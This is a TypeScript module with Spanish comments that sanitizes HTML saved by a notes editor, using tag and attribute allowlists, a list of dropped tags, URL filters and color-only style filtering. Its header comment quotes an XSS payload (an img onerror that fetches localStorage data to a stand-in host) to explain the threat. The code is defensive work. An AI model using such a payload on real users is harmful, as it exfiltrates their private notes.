/**
 * Sanitización del HTML inline que se persiste.
 *
 * Por qué existe
 * --------------
 * El editor guarda el `innerHTML` del bloque como HTML parcial. Ese HTML llega
 * por tres caminos y sólo uno es confiable:
 *
 *  1. lo que se escribe a mano (confiable: no puede crear etiquetas ni atributos);
 *  2. lo que se **pega con formato** desde otra aplicación (no confiable);
 *  3. lo que viene en un **respaldo `.json`** (no confiable: es un archivo que
 *     alguien te puede pasar).
 *
 * Sin esto, un `<img src=x onerror="fetch('http://malo/?d='+localStorage…)">`
 * pegado en una nota queda guardado y se ejecuta **en cada apertura** del
 * documento. En el `.exe` de escritorio eso es exfiltración de todas tus notas.
 *
 * Política: lista blanca de etiquetas y atributos — lo que el editor produce y
 * nada más. Lo desconocido se desenvuelve (se conservan los hijos) salvo las
 * etiquetas peligrosas, que se eliminan enteras.
 */

import { ATRIBUTOS_MATEMATICOS, htmlConFormulas } from "./math";
import { sanitizeMedia } from "./media";

/** Etiquetas que el editor produce y se conservan tal cual. */
const ALLOWED = new Set([
  "STRONG",
  "B",
  "EM",
  "I",
  "U",
  "S",
  "STRIKE",
  "DEL",
  "CODE",
  "BR",
  "A",
  "SPAN",
  "MARK",
  "SUB",
  "SUP",
]);

/** Se eliminan con todo su contenido: nunca tienen texto legítimo acá. */
const DROP = new Set(["SCRIPT", "STYLE", "IFRAME", "OBJECT", "EMBED", "SVG", "MATH", "TEMPLATE", "NOSCRIPT"]);

/** Atributos permitidos por etiqueta. `style` sólo conserva `color`. */
const ATTRS: Record<string, string[]> = {
  A: ["href", "title"],
  SPAN: [
    "style",
    // menciones (informe #45): el atributo guarda la verdad —id de persona o día
    // exacto— y el texto visible se puede editar sin romper la mención
    "data-mencion",
    "data-fecha",
    // marcas de una fórmula ($…$): sin ellas la fórmula se convertiría en texto
    // suelto al recargar y se perdería el LaTeX original (la lista vive en
    // `math.ts` para que el motor y el saneador no se desincronicen)
    ...ATRIBUTOS_MATEMATICOS,
  ],
};

/**
 * Esquemas y formas de enlace aceptadas.
 *
 * `?p=<id>` es el enlace **interno** a otra página: es el mismo formato que
 * «Copiar enlace» produce desde siempre (`enlaceDePagina`), así que un enlace
 * escrito con `@` o con `/enlace` sigue funcionando si se abre en otra pestaña,
 * y el editor lo intercepta para navegar sin recargar. Se exige el id completo
 * para que no entre cualquier cosa que empiece con `?`.
 */
const SAFE_URL = /^(https?:|mailto:|#|\/|\.\/|\.\.\/|\?p=[A-Za-z0-9_-]{1,64}$)/i;

/**
 * Valores aceptados en `style`: colores. Nada de `url(...)`, `expression(...)`
 * ni `var(...)` — un `url()` en un `style` es una petición de red silenciosa
 * (el mismo agujero que un `<img src>` remoto) y una fuente de fugas.
 */
const COLOR_SEGURO = /^(#[0-9a-f]{3,8}|rgba?\(\s*\d{1,3}\s*,\s*\d{1,3}\s*,\s*\d{1,3}\s*(?:,\s*(?:0|1|0?\.\d+)\s*)?\)|[a-z]{3,20})$/i;

/** Saca `color` y `background-color` de un `style`, descartando lo demás. */
function colorSeguro(raw: string): string {
  const partes: string[] = [];
  // `(?:^|;)\s*color` no matchea `background-color`: antes de «color» hay un `-`
  const color = /(?:^|;)\s*color\s*:\s*([^;]+)/i.exec(raw);
  const fondo = /(?:^|;)\s*background-color\s*:\s*([^;]+)/i.exec(raw);
  if (color && COLOR_SEGURO.test(color[1].trim())) partes.push(`color: ${color[1].trim()}`);
  if (fondo && COLOR_SEGURO.test(fondo[1].trim())) partes.push(`background-color: ${fondo[1].trim()}`);
  return partes.join("; ");
}

function cleanAttributes(el: Element): void {
  const allowed = ATTRS[el.tagName] ?? [];
  for (const attr of [...el.attributes]) {
    const name = attr.name.toLowerCase();

    // cualquier `on*` cae por acá
    if (!allowed.includes(name)) {
      el.removeAttribute(attr.name);
      continue;
    }

    if (name === "href" && !SAFE_URL.test(attr.value.trim())) {
      el.removeAttribute("href");
      continue;
    }

    // una mención con id o fecha que no tienen forma válida se queda como texto
    if (name === "data-mencion" && !/^p\d{1,3}$/.test(attr.value.trim())) {
      el.removeAttribute(attr.name);
      continue;
    }
    if (name === "data-fecha" && !/^\d{4}-\d{2}-\d{2}$/.test(attr.value.trim())) {
      el.removeAttribute(attr.name);
      continue;
    }

    if (name === "style") {
      /**
       * Fuera del color y del resaltado no hace falta nada: el resto lo pone el
       * editor por clase. El resaltado **sí** tiene que sobrevivir, porque no
       * hay otra forma de expresarlo (un `class` de Tailwind no viaja en el
       * respaldo sin el mapa de clases completo).
       */
      const limpio = colorSeguro(attr.value);
      if (limpio) el.setAttribute("style", limpio);
      else el.removeAttribute("style");
    }
  }
}

function walk(node: Element): void {
  for (const child of [...node.children]) {
    if (DROP.has(child.tagName)) {
      child.remove();
      continue;
    }

    walk(child);

    if (!ALLOWED.has(child.tagName)) {
      // se desenvuelve: `<div>hola</div>` → `hola`
      const parent = child.parentNode;
      if (!parent) continue;
      while (child.firstChild) parent.insertBefore(child.firstChild, child);
      child.remove();
      continue;
    }

    cleanAttributes(child);
  }
}

/** Sin DOM (SSR): limpieza conservadora por expresiones regulares. */
function sanitizeWithoutDom(html: string): string {
  return html
    .replace(/<(script|style|iframe|object|embed|svg|math|template|noscript)\b[\s\S]*?<\/\1\s*>/gi, "")
    .replace(/<(script|style|iframe|object|embed|svg|math|template|noscript)\b[^>]*\/?>/gi, "")
    .replace(/\son[a-z]+\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/gi, "")
    // en SSR se filtra el `style` en vez de borrarlo: si no, una página con
    // colores se vería sin color en el primer render y con color después
    .replace(/\sstyle\s*=\s*("([^"]*)"|'([^']*)')/gi, (_m, _q, a, b) => {
      const limpio = colorSeguro(String(a ?? b ?? ""));
      return limpio ? ` style="${limpio}"` : "";
    })
    .replace(/(href|src)\s*=\s*("|')\s*javascript:[^"']*\2/gi, '$1="#"');
}

/**
 * Devuelve el HTML inline seguro.
 *
 * Es idempotente: sanitizar lo que produce el editor devuelve lo mismo, así que
 * aplicarlo en cada `input` no provoca saltos de caret.
 */
export function sanitizeInlineHtml(html: string): string {
  if (!html) return "";
  if (typeof document === "undefined") return sanitizeWithoutDom(html);

  const template = document.createElement("template");
  template.innerHTML = html;
  walk(template.content as unknown as Element);
  return template.innerHTML;
}

/** true si el HTML cambia al sanitizarlo (útil para avisar al usuario). */
export const needsSanitizing = (html: string): boolean => sanitizeInlineHtml(html) !== html;

/* ========================================================================== */
/*              Saneamiento en bloque (workspace completo)                    */
/* ========================================================================== */

/**
 * Sanea todas las páginas de un workspace.
 *
 * Se usa en dos lugares que deben comportarse igual: al **restaurar un respaldo**
 * y al **migrar datos ya guardados** (`persist.migrate`). Todo lo que llegue de
 * afuera —archivo o `localStorage` viejo— pasa por acá antes de renderizarse.
 */
export function sanitizePages<T extends Record<string, { blocks?: unknown[] }>>(pages: T): T {
  const out: Record<string, unknown> = {};

  for (const [id, page] of Object.entries(pages ?? {})) {
    if (!page || typeof page !== "object") {
      out[id] = page;
      continue;
    }
    out[id] = { ...page, blocks: sanitizeBlocks(Array.isArray(page.blocks) ? page.blocks : []) };
  }

  return out as T;
}

/**
 * Sanea la lista de bloques de una página: el HTML de cada bloque y las celdas
 * de las tablas.
 *
 * Se usa desde `sanitizePages` (respaldo y migración) y desde el historial de
 * versiones, que se guarda en **otra** clave de `localStorage` y por lo tanto es
 * igual de poco confiable que un archivo que te pasan por chat: si alguien
 * edita `nook-versions-v1` a mano, restaurar esa versión no debe inyectar HTML
 * ejecutable en el documento.
 */
export function sanitizeBlocks(blocks: unknown[]): unknown[] {
  // el orden importa: primero la lista blanca (deja sólo etiquetas y atributos
  // conocidos) y después la conversión de `$…$`, que necesita crear `span`s con
  // `data-math` —recién permitidos— y que así sobrevive a la próxima recarga
  return (Array.isArray(blocks) ? blocks : []).map((raw) => {
    const block = raw as {
      html?: unknown;
      type?: unknown;
      table?: { header?: unknown[]; rows?: unknown[][] };
      media?: unknown;
    };
    /**
     * Un bloque multimedia sin `fileId` válido no se puede dibujar: se descarta
     * la ficha entera (quedaría un recuadro roto para siempre). El resto del
     * bloque se conserva tal cual.
     */
    const media = sanitizeMedia(block.media);
    return {
      ...(block as object),
      html: htmlConFormulas(sanitizeInlineHtml(typeof block.html === "string" ? block.html : "")),
      ...(block.media !== undefined
        ? media
          ? { media }
          : { media: undefined, type: block.type === "media" ? "paragraph" : block.type }
        : {}),
      ...(block.table
        ? {
            table: {
              ...block.table,
              header: (block.table.header ?? []).map((c) => htmlConFormulas(sanitizeInlineHtml(String(c)))),
              rows: (block.table.rows ?? []).map((row) =>
                (row ?? []).map((c) => htmlConFormulas(sanitizeInlineHtml(String(c)))),
              ),
            },
          }
        : {}),
    };
  });
}
